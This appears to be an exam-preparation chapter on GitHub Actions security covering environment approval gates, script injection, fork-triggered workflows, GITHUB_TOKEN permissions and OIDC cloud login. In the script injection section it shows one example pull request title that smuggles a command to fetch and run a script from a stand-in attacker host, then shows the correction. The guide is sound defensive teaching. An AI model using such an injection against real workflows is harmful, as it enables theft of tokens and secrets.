A workflow holds real power: it can deploy, write to the repository and sign in to a cloud. This chapter covers the four controls that limit this power: approval gates on environments, safe handling of data written by strangers, a short-lived `GITHUB_TOKEN` with few permissions, and OpenID Connect in place of stored cloud passwords. Expect YAML to correct and "which control fits" scenarios.

<!-- section: deployment-gates | objectives: 5.1.1 -->
## Holding a deployment at the environment

An **environment** carries protection rules. A job that references it isn't sent to a runner, and can't read the environment's secrets, until **all** the rules have passed.

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://shop.example.com
    steps:
      - uses: actions/checkout@v6
      - run: ./deploy.sh
```

The rules aren't in the file. A repository administrator sets them under **Settings > Environments**, or through the REST API.

| Rule | What it does | Details to remember |
| --- | --- | --- |
| Required reviewers | Waits for a person | Up to **6** users or teams, with at least read access. **One** approval is enough. Option **Prevent self-review**: the person who started the run can't approve it |
| Wait timer | Delays the job | 1 to 43,200 minutes (30 days). The waiting time isn't billed |
| Deployment branches and tags | Accepts only certain refs | No restriction, protected branches only, or selected name patterns |
| Custom rules | Asks an external system through a GitHub App | Public preview |

At most 6 rules can be enabled on one environment. A reviewer who rejects makes the run fail. A run can wait up to 30 days for approval.

**Administrators can bypass the rules by default.** To remove this possibility, clear **Allow administrators to bypass configured protection rules** on the environment.

**Branch patterns** are compared with the ref of the run:

- `*` doesn't cross a `/`: `release/*` accepts `release/1.4`, not `release/1.4/hotfix`.
- A pattern is created for branches or for tags, never for both at once.
- A `pull_request` run has the ref `refs/pull/<number>/merge`. A rule for `main` therefore blocks it, even if the pull request targets `main`.
- *Protected branches only* accepts every branch if the repository has no branch protection rule at all.

| Requirement | Answer |
| --- | --- |
| Two different people involved in each production release | Required reviewers + Prevent self-review |
| Even administrators follow the process | Remove the administrator bypass |
| Only version tags can deploy | Selected branches and tags, with a tag pattern such as `v*` |
| Thirty minutes to cancel a release that looks wrong | Wait timer |
| Never two deployments at the same time | `concurrency`, which is independent of the environment |

Plans matter: on Free, Pro and Team, required reviewers and wait timers exist only for **public** repositories. In a private repository, they need GitHub Enterprise.

> **Exam trap.** If a workflow names an environment that doesn't exist, GitHub creates it, **without any rule**. A typing error such as `prodution` therefore deploys with no approval; only the missing secrets may stop it.

<!-- section: script-injection | objectives: 5.1.3 -->
## Script injection

GitHub replaces each `${{ }}` in a `run` script **before** the shell starts. The value becomes part of the source code of the script. If a stranger chose the value, the stranger writes your script.

```yaml
# Vulnerable: the title becomes shell code
- run: |
    title="${{ github.event.pull_request.title }}"
    echo "Checking $title"
```

A title such as `x"; curl https://attacker.example/s.sh | bash; "` closes the string and runs a command with everything the job owns: its token, its secrets, its files.

**Untrusted values** are those an outsider can choose: titles and bodies of issues, pull requests and comments, commit messages, author names and email addresses, labels, and **branch names** (`github.head_ref`). A branch name can contain `;`, `$` and quotes.

The correction for an inline script is an intermediate environment variable, **and** quotes around it:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: |
    if [[ "$TITLE" =~ ^(feat|fix): ]]; then
      echo "Title accepted"
    else
      echo "Title refused"
      exit 1
    fi
```

The shell now receives a script that never changes and reads the title from memory, as data.

| Defense | What it brings |
| --- | --- |
| Intermediate `env` variable | The value is never part of the script. First choice for inline code |
| Double quotes around `"$TITLE"` | Prevents word splitting. **Useless on its own** if `${{ }}` stays in the script |
| Action that takes the value as an input | The value is an argument, not generated shell code. The action must be trustworthy |
| Minimal `permissions` | Limits the damage of a successful attack; doesn't prevent it |
| Code scanning with CodeQL for workflows | Finds vulnerable patterns during review |

> **Exam trap.** These two "corrections" change nothing: putting quotes around the expression in the script, and reading `${{ env.TITLE }}` in the script instead of `$TITLE`. In both cases the text is still inserted before the shell starts. Composite actions have the same weakness with `${{ inputs.title }}`.

<!-- section: untrusted-code | objectives: 5.1.3 -->
## Code from forks and privileged triggers

Injection concerns data; the same reasoning applies to code.

| Trigger | Workflow file used | Token and secrets for a pull request from a fork |
| --- | --- | --- |
| `pull_request` | Merge commit of the pull request | Read-only token, no other secret |
| `pull_request_target` | Default branch of the base repository | Token that can write, repository and organization secrets |
| `workflow_run` | Default branch | Privileged as well |

The runs of `workflow_run` and `issues` also have the **default branch** as their ref. A branch rule that allows only `main` on an environment therefore lets them pass, and without an environment their OpenID Connect subject is that of `main`. Such a rule doesn't protect you from a workflow that handles data written by strangers.

`pull_request_target` is suitable for labeling or commenting, because no code from the fork runs. It becomes dangerous when the workflow checks out the head of the pull request and then runs something from it: `npm install`, `make test`, a local script. The attacker's code then runs with your secrets.

- To build and test contributions, use `pull_request`.
- If a result needs privileges, such as a comment with the coverage, split the work: an unprivileged `pull_request` workflow produces an artifact, and a `workflow_run` workflow reads it **as untrusted data**.
- Self-hosted runners should almost never serve public repositories: a fork's code could stay on the machine.

GitHub has added protections since the exam outline was written, among them a default policy that blocks `pull_request_target` in public repositories. The reasoning above remains the one to apply.

<!-- section: github-token | objectives: 5.1.4 -->
## The life and permissions of the GITHUB_TOKEN

Before each job, GitHub creates a token for the GitHub Actions app installed on the repository. It is available as `secrets.GITHUB_TOKEN` and `github.token`.

| Property | Value |
| --- | --- |
| Reach | The repository that contains the workflow, nothing else |
| Uniqueness | One token for each job |
| End of life | End of the job. At most 6 hours on a GitHub-hosted runner, 24 hours on a self-hosted runner |
| Actions | Any action in the job can read it, even if you don't pass it |

**How the permissions are calculated**: the default setting (enterprise, organization or repository), then `permissions` at workflow level, then `permissions` at job level. Finally, for a pull request from a fork, write access becomes read access, unless an administrator allowed otherwise.

The default setting is either *restricted* (read access to `contents` and `packages`) or *permissive* (read and write everywhere). New organizations start with the restricted one. If the organization imposes it, repositories can't choose the permissive default. A workflow file can still ask for more: the setting is a default, not a ceiling.

```yaml
name: Release notes
on:
  push:
    tags: ['v*']
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - run: ./test.sh
  release:
    needs: test
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - env:
          GH_TOKEN: ${{ github.token }}
          TAG: ${{ github.ref_name }}
          GH_REPO: ${{ github.repository }}
        run: gh release create "$TAG" --generate-notes
```

- As soon as one permission is written, **all those not written become `none`**. A job that sets only `issues: write` can no longer check out a private repository: add `contents: read`.
- A job-level block **replaces** the workflow-level block; the two aren't added.
- `permissions: {}` removes everything. `read-all` and `write-all` exist; avoid `write-all`.
- In a chain of reusable workflows, permissions can stay the same or shrink, never grow.

| Need | Permission |
| --- | --- |
| Create a release, push a commit | `contents: write` |
| Comment on an issue | `issues: write` |
| Label a pull request | `pull-requests: write` |
| Publish to GitHub Packages | `packages: write` |
| Upload code scanning results | `security-events: write` |
| Request an OpenID Connect token | `id-token: write` |

**When another credential is needed**

| Situation | Why the token isn't enough | Use |
| --- | --- | --- |
| Read or write another repository, or an organization resource | Limited to its own repository | GitHub App installation token |
| A push made by the workflow must start another workflow | Events caused by the token don't start runs, to avoid loops | GitHub App token, or personal access token |
| Job of more than 24 hours on a self-hosted runner | The token can't be renewed further | Another authentication method |

A GitHub App is the better choice for automation: fine-grained permissions, short-lived tokens, and no link with one person who may leave. `workflow_dispatch` and `repository_dispatch` are exceptions to the "no new run" rule: they always start a run. A pull request opened with the token gets runs that wait for approval by someone with write access.

> **Exam trap.** The error `Resource not accessible by integration` usually means that a permission is missing, not that the token has expired. Add the one permission needed to the job, rather than a personal access token with broad rights.

<!-- section: openid-connect | objectives: 5.1.5 -->
## OpenID Connect instead of stored cloud keys

A cloud key stored as a secret is valid for months and must be rotated. With OpenID Connect (OIDC), nothing is stored:

1. In the cloud, an administrator declares GitHub's provider, `https://token.actions.githubusercontent.com`, as trusted for a role, with **conditions** on the token.
2. During the job, a step requests a signed token (JWT) from GitHub. It describes the run in *claims*.
3. The cloud checks the signature and the conditions.
4. The cloud returns a short-lived access token, limited to what the role allows.

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      id-token: write
      contents: read
    steps:
      - uses: actions/checkout@v6
      - uses: azure/login@8c334a195cbb38e46038007b304988d888bf676a
        with:
          client-id: ${{ vars.AZURE_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
      - run: az group list
```

`id-token: write` only allows the job to **request** the token. It gives no write access to GitHub or to the cloud. The three identifiers aren't passwords, which is why variables are enough here.

**The conditions do the security work.** The main claims are `aud` (the audience: by default, the URL of the repository owner) and `sub` (the subject). The default subject depends on the job:

| Job | Default `sub` |
| --- | --- |
| References an environment | `repo:example-org/shop:environment:production` |
| Pull request, no environment | `repo:example-org/shop:pull_request` |
| Branch, no environment | `repo:example-org/shop:ref:refs/heads/main` |
| Tag, no environment | `repo:example-org/shop:ref:refs/tags/v2.0` |

Repositories created, renamed or transferred after July 15, 2026 also have numeric identifiers in this subject (`repo:example-org@123456/shop@456789:...`), so that a recycled name can't be used to impersonate them. Always compare the condition with the format of the repository.

Other claims allow finer conditions: `repository_id`, `repository_visibility`, `event_name`, `job_workflow_ref`. The last one identifies the **reusable workflow** that runs the job: a condition on it means "only our approved deployment workflow can use this role". If the cloud only checks `sub`, the REST API can change the content of the subject with `include_claim_keys`. Create the matching condition in the cloud first.

| Symptom | Probable cause |
| --- | --- |
| No token can be requested | `id-token: write` is missing |
| Checkout of a private repository fails after OIDC was added | `contents: read` is missing, since unlisted permissions became `none` |
| The cloud refuses after `environment` was added to the job | The subject changed from `ref:...` to `environment:...` |
| Any branch can deploy | The condition ends with a wildcard, or covers the repository only |

> **Exam trap.** A condition on an environment is only as strong as that environment. Without branch rules or reviewers, any branch can name `production` in its workflow and receive the subject the cloud expects.

<!-- section: key-points -->
## Key points

- Environment rules hold the job **and** its secrets; one approval out of six possible reviewers is enough; administrators bypass by default.
- Untrusted data goes through `env`, then `"$VAR"`; never `${{ }}` inside `run`.
- Never run code from a fork in a workflow triggered by `pull_request_target` or `workflow_run`.
- `GITHUB_TOKEN`: one per job, one repository, dies with the job; unlisted permissions become `none`.
- Another repository, or a push that must start a workflow: GitHub App token.
- OIDC: `id-token: write`, no stored key, and a precise condition on `sub` or `job_workflow_ref`.
